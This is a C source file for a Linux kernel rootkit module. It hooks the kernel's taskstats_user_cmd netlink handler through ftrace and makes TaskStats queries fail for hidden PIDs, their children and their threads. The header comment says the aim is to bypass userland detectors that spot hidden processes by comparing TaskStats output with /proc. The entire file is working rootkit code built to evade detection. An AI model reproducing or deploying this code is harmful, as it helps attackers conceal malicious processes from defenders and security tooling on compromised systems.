/*
 * TaskStats Netlink Hook (Anti-Detection)
 *
 * Certain userland detectors leverage TaskStats (TASKSTATS netlink)
 * to uncover hidden processes.
 *
 * The detection logic is simple: if a PID is present in cgroup.procs
 * and TaskStats successfully returns statistics for it, but
 * /proc/<pid> is missing, the process is classified as hidden.
 *
 * So for bypass this, we need to hook the taskstats_user_cmd and deliberately 
 * fail requests targeting concealed PIDs, preventing userland tools
 * from correlating TaskStats output with non-existent /proc entries.
 */

#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include "../include/task.h"

static int (*orig_taskstats_user_cmd)(struct sk_buff *skb, struct genl_info *info);

static notrace bool is_pid_hidden_ts(pid_t pid)
{
    if (pid <= 0)
        return false;

    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}

static notrace int hook_taskstats_user_cmd(struct sk_buff *skb, struct genl_info *info)
{
    pid_t pid = 0;
    
    if (!orig_taskstats_user_cmd)
        return -EINVAL;
    
    if (!info)
        return orig_taskstats_user_cmd(skb, info);
    
    if (info->attrs) {
        if (info->attrs[TASKSTATS_CMD_ATTR_PID]) {
            pid = nla_get_u32(info->attrs[TASKSTATS_CMD_ATTR_PID]);
        }
        else if (info->attrs[TASKSTATS_CMD_ATTR_TGID]) {
            pid = nla_get_u32(info->attrs[TASKSTATS_CMD_ATTR_TGID]);
        }
    }
    
    if (pid > 0 && is_pid_hidden_ts(pid)) {
        return -ESRCH;
    }
    
    return orig_taskstats_user_cmd(skb, info);
}

static notrace int hook_taskstats_user_cmd_kp(struct pt_regs *regs)
{
    struct genl_info *info = (struct genl_info *)regs->si;
    pid_t pid = 0;

    if (!info || !info->attrs)
        return 0;
    if (info->attrs[TASKSTATS_CMD_ATTR_PID])
        pid = nla_get_u32(info->attrs[TASKSTATS_CMD_ATTR_PID]);
    else if (info->attrs[TASKSTATS_CMD_ATTR_TGID])
        pid = nla_get_u32(info->attrs[TASKSTATS_CMD_ATTR_TGID]);
    if (pid > 0 && is_pid_hidden_ts(pid))
        return -ESRCH;
    return 0;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook taskstats_hooks[] = {
    HOOK("taskstats_user_cmd", hook_taskstats_user_cmd, &orig_taskstats_user_cmd),
};
#else
static struct ftrace_hook taskstats_hooks[] = {
    HOOK("taskstats_user_cmd", hook_taskstats_user_cmd_kp, NULL),
};
#endif

notrace int taskstats_hook_init(void)
{
    int err = fh_install_hooks(taskstats_hooks, ARRAY_SIZE(taskstats_hooks));
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    /* Static genl op may be inlined/absent on a distro kernel; do not fail
     * module load for an optional anti-oracle hook. */
    if (err == -ENOENT)
        err = 0;
#endif
    return err;
}

notrace void taskstats_hook_exit(void)
{
    fh_remove_hooks(taskstats_hooks, ARRAY_SIZE(taskstats_hooks));
}
